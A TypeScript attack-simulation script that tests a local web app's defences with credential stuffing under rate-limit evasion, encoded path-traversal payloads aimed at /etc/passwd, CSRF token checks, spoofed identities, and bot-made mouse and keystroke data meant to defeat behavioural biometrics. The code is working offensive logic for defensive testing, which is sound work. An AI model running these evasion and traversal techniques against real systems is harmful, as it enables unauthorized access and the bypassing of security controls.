/**
 * Sophisticated Attack Simulation Script
 * 
 * This script simulates advanced attack techniques trying to bypass our security measures.
 * It attempts to emulate a sophisticated attacker using multiple evasion techniques.
 * 
 * WARNING: Run this only in development/test environments, never in production.
 * This is for educational and testing purposes only.
 */

import fetch from 'node-fetch';
import { spawnSync } from 'child_process';
import * as fs from 'fs';
import * as path from 'path';
import * as crypto from 'crypto';

// Base configuration
const CONFIG = {
  target: 'http://localhost:5000',
  proxyUrl: '', // Set to a proxy URL if using one for testing
  validCredentials: {
    accessCode: '4323', // Valid credentials for testing bypasses
  },
  invalidCredentials: {
    accessCode: '1111', // Invalid for testing blocks
  },
  outputDir: './attack-results',
  delayBetweenRequests: 500, // milliseconds
  userAgents: [
    // Normal browser user agents
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
    // Tool user agents
    'curl/7.79.1',
    'Python-urllib/3.9',
    // Suspicious browser fingerprints
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
    // Spoofed/anonymized user agents
    'Mozilla/5.0 (Windows NT 10.0; rv:91.0) Gecko/20100101 Firefox/91.0',
  ],
};

// Store cookies between requests
let cookies: string[] = [];

/**
 * Initialize attack environment
 */
async function initialize() {
  console.log('🔴 INITIALIZING SOPHISTICATED ATTACK SIMULATION');
  console.log('⚠️  THIS IS FOR TESTING PURPOSES ONLY');
  
  // Create output directory if it doesn't exist
  if (!fs.existsSync(CONFIG.outputDir)) {
    fs.mkdirSync(CONFIG.outputDir, { recursive: true });
  }
  
  // Initialize attack log
  const logPath = path.join(CONFIG.outputDir, 'attack-log.txt');
  fs.writeFileSync(logPath, `ATTACK SIMULATION LOG - ${new Date().toISOString()}\n\n`);
  
  return {
    log: (message: string) => {
      const timestamp = new Date().toISOString();
      const logMessage = `[${timestamp}] ${message}\n`;
      fs.appendFileSync(logPath, logMessage);
      console.log(message);
    }
  };
}

/**
 * Make HTTP request with evasion techniques
 */
async function makeRequest(url: string, options: any = {}) {
  // Apply defaults
  const finalOptions = {
    method: 'GET',
    ...options,
    headers: {
      'User-Agent': CONFIG.userAgents[Math.floor(Math.random() * CONFIG.userAgents.length)],
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.5',
      'Connection': 'keep-alive',
      ...(options.headers || {}),
    },
  };
  
  // Add cookies if we have them
  if (cookies.length > 0) {
    finalOptions.headers['Cookie'] = cookies.join('; ');
  }
  
  // Add proxy if configured
  const fetchOptions: any = { ...finalOptions };
  // Proxy agent would be added here in a Node.js context
  // We're omitting this for browser compatibility
  
  try {
    const response = await fetch(url, fetchOptions);
    
    // Store cookies for future requests
    const setCookieHeaders = response.headers.raw()['set-cookie'];
    if (setCookieHeaders) {
      cookies = cookies.concat(setCookieHeaders);
    }
    
    // Store CSRF token if present
    const responseText = await response.text();
    const csrfMatch = responseText.match(/name="csrf-token"\s+content="([^"]+)"/i);
    if (csrfMatch && csrfMatch[1]) {
      finalOptions.csrfToken = csrfMatch[1];
    }
    
    return {
      status: response.status,
      headers: response.headers.raw(),
      body: responseText,
      csrfToken: finalOptions.csrfToken,
    };
  } catch (error) {
    return {
      error: error.message,
      status: 0,
      headers: {},
      body: '',
    };
  }
}

/**
 * Simulate browser fingerprinting evasion
 */
function generateEvasiveFingerprint() {
  // Common values for popular browsers
  return {
    // Randomize to appear like a normal browser
    userAgent: CONFIG.userAgents[0], // Use Chrome UA
    screenResolution: '1920x1080',
    colorDepth: 24,
    timezone: 'America/New_York',
    timezoneOffset: 240,
    localStorage: true,
    sessionStorage: true,
    cookie: true,
    // These would evade simple fingerprinting
    canvas: crypto.randomBytes(10).toString('hex'), // Random canvas hash
    webgl: crypto.randomBytes(10).toString('hex'),  // Random WebGL hash
    // Privacy browser features
    doNotTrack: 1,
    hardwareConcurrency: 8,
    deviceMemory: 8,
    plugins: ['Chrome PDF Plugin', 'Chrome PDF Viewer', 'Native Client'],
    languages: ['en-US', 'en'],
  };
}

/**
 * Attack 1: Attempt credential stuffing with login rate limiting evasion
 */
async function attackCredentialStuffing(logger: any) {
  logger.log('ATTACK: Credential Stuffing with Rate Limiting Evasion');
  
  // Randomize request details to evade rate limiting
  const results = [];
  
  // Different usernames and similar passwords using common patterns
  const attackCredentials = [
    { accessCode: '1234' },
    { accessCode: '4321' },
    { accessCode: '4323' }, // Valid
    { accessCode: '0000' },
    { accessCode: 'admin' },
    { accessCode: 'password' },
  ];
  
  // Try each credential with evasion techniques
  for (let i = 0; i < attackCredentials.length; i++) {
    const credential = attackCredentials[i];
    
    // Randomize user agent for each request
    const userAgent = CONFIG.userAgents[Math.floor(Math.random() * CONFIG.userAgents.length)];
    
    // Randomize request headers
    const headers: any = {
      'User-Agent': userAgent,
      'X-Forwarded-For': `192.168.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}`, // Spoof IP
      'Accept-Language': ['en-US,en;q=0.9', 'en-GB,en;q=0.8', 'fr-FR,fr;q=0.7'][Math.floor(Math.random() * 3)],
    };
    
    // Get CSRF token if needed
    let csrfToken = '';
    try {
      const loginPage = await makeRequest(`${CONFIG.target}/auth`, { headers });
      csrfToken = loginPage.csrfToken || '';
      if (csrfToken) {
        headers['X-CSRF-Token'] = csrfToken;
      }
    } catch (error) {
      logger.log(`Error getting CSRF token: ${error.message}`);
    }
    
    // Add random delay to evade timing-based rate limiting
    const randomDelay = CONFIG.delayBetweenRequests + Math.floor(Math.random() * 2000);
    await new Promise(resolve => setTimeout(resolve, randomDelay));
    
    // Attempt login
    logger.log(`Attempting login with accessCode: ${credential.accessCode}`);
    try {
      const response = await makeRequest(`${CONFIG.target}/api/auth/login`, {
        method: 'POST',
        headers: {
          ...headers,
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(credential),
      });
      
      results.push({
        credential,
        status: response.status,
        success: response.status === 200,
      });
      
      logger.log(`Login attempt result: ${response.status}`);
      
      // If successful, logout to prepare for next attempt
      if (response.status === 200) {
        logger.log(`⚠️  SUCCESSFUL LOGIN WITH: ${credential.accessCode}`);
        await makeRequest(`${CONFIG.target}/api/auth/logout`, {
          method: 'POST',
          headers: {
            ...headers,
            'Content-Type': 'application/json',
          },
        });
        cookies = []; // Clear cookies for next attempt
      }
    } catch (error) {
      logger.log(`Error during login attempt: ${error.message}`);
    }
  }
  
  return results;
}

/**
 * Attack 2: Attempt path traversal with filter evasion
 */
async function attackPathTraversal(logger: any) {
  logger.log('ATTACK: Path Traversal with Filter Evasion');
  
  const results = [];
  
  // Path traversal payloads with encoding variations to bypass filters
  const traversalPaths = [
    '/api/../../../etc/passwd', // Basic
    '/api/..%2f..%2f..%2fetc%2fpasswd', // URL encoded
    '/api/%2e%2e/%2e%2e/%2e%2e/etc/passwd', // Double URL encoded
    '/api/..\\../\\../etc/passwd', // Backslash variation
    '/api/files/..%252f..%252f..%252fetc%252fpasswd', // Double URL encoded
    '/api/files/file.txt;/../../../etc/passwd', // Path parameter confusion
    '/api/files/..%c0%af..%c0%af..%c0%afetc%c0%afpasswd', // Unicode normalize variation
    '/api/files/image.jpg/.././.././.././etc/passwd', // Collapsed dot-dot
  ];
  
  for (const path of traversalPaths) {
    // Add random delay between requests
    await new Promise(resolve => setTimeout(resolve, CONFIG.delayBetweenRequests));
    
    logger.log(`Attempting path traversal: ${path}`);
    try {
      const response = await makeRequest(`${CONFIG.target}${path}`);
      
      results.push({
        path,
        status: response.status,
        bodyLength: response.body.length,
        suspicious: response.body.includes('root:') || response.body.includes('/bin/bash'),
      });
      
      logger.log(`Path traversal result: ${response.status}`);
    } catch (error) {
      logger.log(`Error during path traversal attempt: ${error.message}`);
    }
  }
  
  return results;
}

/**
 * Attack 3: Attempt CSRF exploitation
 */
async function attackCsrf(logger: any) {
  logger.log('ATTACK: CSRF Exploitation');
  
  // First login to establish a session
  let csrfToken = '';
  
  try {
    // Get initial CSRF token
    const initialPage = await makeRequest(`${CONFIG.target}/`);
    csrfToken = initialPage.csrfToken || '';
    
    // Login with valid credentials
    const loginResponse = await makeRequest(`${CONFIG.target}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-CSRF-Token': csrfToken,
      },
      body: JSON.stringify(CONFIG.validCredentials),
    });
    
    if (loginResponse.status !== 200) {
      logger.log(`Failed to login for CSRF test: ${loginResponse.status}`);
      return { success: false, reason: 'login_failed' };
    }
    
    logger.log('Successfully logged in, attempting CSRF attacks');
    
    // Now try various CSRF attack patterns
    const csrfResults = [];
    
    // 1. Missing CSRF token
    const missingTokenResult = await makeRequest(`${CONFIG.target}/api/team`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        codeName: 'EvilTeamMember',
        role: 'Operator',
        status: 'active',
      }),
    });
    
    csrfResults.push({
      type: 'missing_token',
      status: missingTokenResult.status,
      protected: missingTokenResult.status === 403,
    });
    
    // 2. Invalid CSRF token
    const invalidTokenResult = await makeRequest(`${CONFIG.target}/api/team`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-CSRF-Token': 'invalid-token-' + crypto.randomBytes(16).toString('hex'),
      },
      body: JSON.stringify({
        codeName: 'EvilTeamMember2',
        role: 'Operator',
        status: 'active',
      }),
    });
    
    csrfResults.push({
      type: 'invalid_token',
      status: invalidTokenResult.status,
      protected: invalidTokenResult.status === 403,
    });
    
    // 3. Get new valid token but try to use it after logout/login (token invalidation)
    const newPage = await makeRequest(`${CONFIG.target}/`);
    const newToken = newPage.csrfToken || '';
    
    // Logout
    await makeRequest(`${CONFIG.target}/api/auth/logout`, {
      method: 'POST',
      headers: {
        'X-CSRF-Token': newToken,
      },
    });
    
    // Login again
    await makeRequest(`${CONFIG.target}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-CSRF-Token': newToken, // Using token from before logout
      },
      body: JSON.stringify(CONFIG.validCredentials),
    });
    
    // Try to use the now-invalid token
    const oldTokenResult = await makeRequest(`${CONFIG.target}/api/team`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-CSRF-Token': newToken, // This should be invalid after re-login
      },
      body: JSON.stringify({
        codeName: 'EvilTeamMember3',
        role: 'Operator',
        status: 'active',
      }),
    });
    
    csrfResults.push({
      type: 'session_changed_token',
      status: oldTokenResult.status,
      protected: oldTokenResult.status === 403,
    });
    
    return {
      success: true,
      results: csrfResults,
    };
  } catch (error) {
    logger.log(`Error during CSRF attack: ${error.message}`);
    return { success: false, reason: 'error', error: error.message };
  }
}

/**
 * Attack 4: Multiple Identity/Device Simulation
 */
async function attackMultipleIdentities(logger: any) {
  logger.log('ATTACK: Multiple Identity/Location Simulation');
  
  const sessions = [];
  
  // Create several sessions with the same valid credentials but different fingerprints/geolocations
  for (let i = 0; i < 3; i++) {
    // Generate random fingerprint data
    const fingerprint = {
      userAgent: CONFIG.userAgents[i % CONFIG.userAgents.length],
      screen: { width: 1920, height: 1080 },
      timezoneOffset: [-480, -360, -240, 0, 60, 120, 330, 480][i % 8], // Different timezone offsets
      language: ['en-US', 'en-GB', 'fr-FR', 'de-DE', 'ja-JP'][i % 5],
      platform: ['Win32', 'MacIntel', 'Linux x86_64'][i % 3],
      deviceMemory: [2, 4, 8, 16][i % 4],
      hardwareConcurrency: [2, 4, 6, 8, 12][i % 5],
    };
    
    // Simulate different IP address via header (note: normally this wouldn't work, just for simulation)
    const geoIpHeader = {
      'X-Forwarded-For': [
        '203.0.113.' + (10 + i), // Varied IPs
        '8.8.8.' + (10 + i),
        '198.51.100.' + (10 + i),
      ][i % 3],
    };
    
    logger.log(`Creating session with identity ${i+1}`);
    
    try {
      // Clear previous cookies for new session
      cookies = [];
      
      // Get CSRF token
      const initialPage = await makeRequest(`${CONFIG.target}/`, {
        headers: {
          ...geoIpHeader,
          'User-Agent': fingerprint.userAgent,
        },
      });
      
      // Login
      const loginResponse = await makeRequest(`${CONFIG.target}/api/auth/login`, {
        method: 'POST',
        headers: {
          ...geoIpHeader,
          'User-Agent': fingerprint.userAgent,
          'Content-Type': 'application/json',
          'X-CSRF-Token': initialPage.csrfToken || '',
        },
        body: JSON.stringify(CONFIG.validCredentials),
      });
      
      // Submit fingerprint data
      const fingerprintResponse = await makeRequest(`${CONFIG.target}/api/security/fingerprint`, {
        method: 'POST',
        headers: {
          ...geoIpHeader,
          'User-Agent': fingerprint.userAgent,
          'Content-Type': 'application/json',
          'X-CSRF-Token': initialPage.csrfToken || '',
        },
        body: JSON.stringify({ fingerprint }),
      });
      
      // Check if login was successful
      sessions.push({
        identity: i + 1,
        userAgent: fingerprint.userAgent,
        geoIp: geoIpHeader['X-Forwarded-For'],
        loginStatus: loginResponse.status,
        fingerprintStatus: fingerprintResponse.status,
        fingerprintResult: fingerprintResponse.body,
      });
      
      // Do some activity in the session
      await makeRequest(`${CONFIG.target}/api/operations`, {
        headers: {
          ...geoIpHeader,
          'User-Agent': fingerprint.userAgent,
        },
      });
      
      // Logout to prepare for next session
      await makeRequest(`${CONFIG.target}/api/auth/logout`, {
        method: 'POST',
        headers: {
          ...geoIpHeader,
          'User-Agent': fingerprint.userAgent,
          'X-CSRF-Token': initialPage.csrfToken || '',
        },
      });
    } catch (error) {
      logger.log(`Error with identity ${i+1}: ${error.message}`);
    }
  }
  
  return sessions;
}

/**
 * Attack 5: Timing-based behavior simulation to bypass behavioral biometrics
 */
async function attackBehavioralAnalysis(logger: any) {
  logger.log('ATTACK: Behavioral Analysis Bypass Attempt');
  
  // Start with a clean session
  cookies = [];
  
  try {
    // Get initial page and CSRF token
    const initialPage = await makeRequest(`${CONFIG.target}/`);
    const csrfToken = initialPage.csrfToken || '';
    
    // Login
    const loginResponse = await makeRequest(`${CONFIG.target}/api/auth/login`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-CSRF-Token': csrfToken,
      },
      body: JSON.stringify(CONFIG.validCredentials),
    });
    
    if (loginResponse.status !== 200) {
      logger.log(`Failed to login for behavioral analysis test: ${loginResponse.status}`);
      return { success: false, reason: 'login_failed' };
    }
    
    logger.log('Successfully logged in, performing human-like behavior simulation');
    
    // Collect pages to navigate to
    const pagesToVisit = [
      '/',
      '/dashboard',
      '/operations',
      '/team',
      '/security',
    ];
    
    const results = [];
    
    // Simulate human-like mouse movements
    const simulateMouseMovements = async (count: number) => {
      // Generate realistic mouse movement data
      const movements = [];
      let x = 500;
      let y = 500;
      
      for (let i = 0; i < count; i++) {
        // Simulate natural mouse movement with slight acceleration/deceleration
        // This is a simple approach; real human movement is more complex
        const destX = 200 + Math.random() * 800;
        const destY = 200 + Math.random() * 400;
        
        const steps = 10 + Math.floor(Math.random() * 20);
        const speedVariation = Math.random() * 0.3 + 0.85; // 0.85 to 1.15
        
        for (let j = 0; j < steps; j++) {
          // Add slight curved path to make it more human-like
          const progress = j / steps;
          const easeProgress = progress < 0.5 ? 2 * progress * progress : 1 - Math.pow(-2 * progress + 2, 2) / 2;
          
          // Move toward destination with natural curve
          x = x + (destX - x) * easeProgress * speedVariation;
          y = y + (destY - y) * easeProgress * speedVariation;
          
          // Add slight jitter like a human hand would
          x += (Math.random() * 2 - 1) * (1 - easeProgress);
          y += (Math.random() * 2 - 1) * (1 - easeProgress);
          
          movements.push({
            x: Math.round(x),
            y: Math.round(y),
            timestamp: Date.now(),
          });
          
          // Wait a bit between movements to simulate real timing
          await new Promise(resolve => setTimeout(resolve, 10 + Math.random() * 20));
        }
      }
      
      return movements;
    };
    
    // Simulate human-like keyboard input
    const simulateKeyboardInput = async (text: string) => {
      const keyEvents = [];
      
      for (let i = 0; i < text.length; i++) {
        const char = text[i];
        
        // Key down
        keyEvents.push({
          type: 'keydown',
          key: char,
          timestamp: Date.now(),
        });
        
        // Realistic typing delay (variable)
        // Humans don't type at perfectly consistent intervals
        const delay = 100 + (Math.random() * 150);
        
        // Add occasional longer pauses like a human would
        const isLongPause = Math.random() < 0.1; // 10% chance of a pause
        if (isLongPause) {
          await new Promise(resolve => setTimeout(resolve, 500 + Math.random() * 1000));
        } else {
          await new Promise(resolve => setTimeout(resolve, delay));
        }
        
        // Key up
        keyEvents.push({
          type: 'keyup',
          key: char,
          timestamp: Date.now(),
        });
        
        // Small delay between keydown and next keyup
        await new Promise(resolve => setTimeout(resolve, 30 + Math.random() * 50));
      }
      
      return keyEvents;
    };
    
    // Visit each page with realistic timing and behavior
    for (const page of pagesToVisit) {
      // Navigate to page
      const pageResponse = await makeRequest(`${CONFIG.target}${page}`);
      
      // Wait like a human would to read the page
      const readTime = 2000 + Math.random() * 5000;
      await new Promise(resolve => setTimeout(resolve, readTime));
      
      // Simulate mouse movements on the page
      const mouseMovements = await simulateMouseMovements(3 + Math.floor(Math.random() * 5));
      
      // Simulate some typing if there might be a form
      let keyboardEvents = [];
      if (page === '/operations' || page === '/team') {
        keyboardEvents = await simulateKeyboardInput('test data entry');
      }
      
      // Submit behavioral data
      const behaviorResponse = await makeRequest(`${CONFIG.target}/api/security/behavior`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-CSRF-Token': csrfToken,
        },
        body: JSON.stringify({
          navigationHistory: [{ url: page, timestamp: Date.now() }],
          mouseData: {
            movements: mouseMovements,
            straightLineRatio: 0.3, // Typical human ratio
            clicks: [],
          },
          keyboardData: {
            events: keyboardEvents,
            intervals: keyboardEvents.map(() => 100 + Math.random() * 100),
          },
          formFillingSpeed: 5 + Math.random() * 2, // Human-like speed
          interactionTimestamps: Array(20).fill(0).map((_, i) => Date.now() - (i * 1000 * (1 + Math.random() * 0.2))),
        }),
      });
      
      results.push({
        page,
        readTime,
        mouseMovements: mouseMovements.length,
        keyboardEvents: keyboardEvents.length,
        behaviorResponseStatus: behaviorResponse.status,
        behaviorResponseBody: behaviorResponse.body,
      });
    }
    
    return {
      success: true,
      results,
    };
  } catch (error) {
    logger.log(`Error during behavioral analysis bypass: ${error.message}`);
    return { success: false, reason: 'error', error: error.message };
  }
}

/**
 * Run all sophisticated attack simulations
 */
async function runSophisticatedAttacks() {
  // Initialize attack environment
  const { log } = await initialize();
  
  // Create output file for attack results
  const resultsFile = path.join(CONFIG.outputDir, 'attack-results.json');
  const results: any = {
    timestamp: new Date().toISOString(),
    target: CONFIG.target,
    attacks: {},
  };
  
  // 1. Credential Stuffing with Rate Limiting Evasion
  log('🔴 Running credential stuffing attack with evasion techniques...');
  results.attacks.credentialStuffing = await attackCredentialStuffing({
    log: (msg: string) => log(`[CREDENTIAL STUFFING] ${msg}`)
  });
  
  // 2. Path Traversal with Filter Evasion
  log('🔴 Running path traversal attack with evasion techniques...');
  results.attacks.pathTraversal = await attackPathTraversal({
    log: (msg: string) => log(`[PATH TRAVERSAL] ${msg}`)
  });
  
  // 3. CSRF Exploitation
  log('🔴 Running CSRF exploitation attempts...');
  results.attacks.csrf = await attackCsrf({
    log: (msg: string) => log(`[CSRF] ${msg}`)
  });
  
  // 4. Multiple Identities/Locations
  log('🔴 Running multiple identity/location simulation...');
  results.attacks.multipleIdentities = await attackMultipleIdentities({
    log: (msg: string) => log(`[MULTIPLE IDENTITIES] ${msg}`)
  });
  
  // 5. Behavioral Analysis Bypass
  log('🔴 Running behavioral analysis bypass attempt...');
  results.attacks.behavioralBypass = await attackBehavioralAnalysis({
    log: (msg: string) => log(`[BEHAVIORAL] ${msg}`)
  });
  
  // Save results
  fs.writeFileSync(resultsFile, JSON.stringify(results, null, 2));
  
  log('✅ Attack simulation completed');
  log(`📊 Results saved to ${resultsFile}`);
  
  return results;
}

// Run the sophisticated attacks
runSophisticatedAttacks();

export { runSophisticatedAttacks };
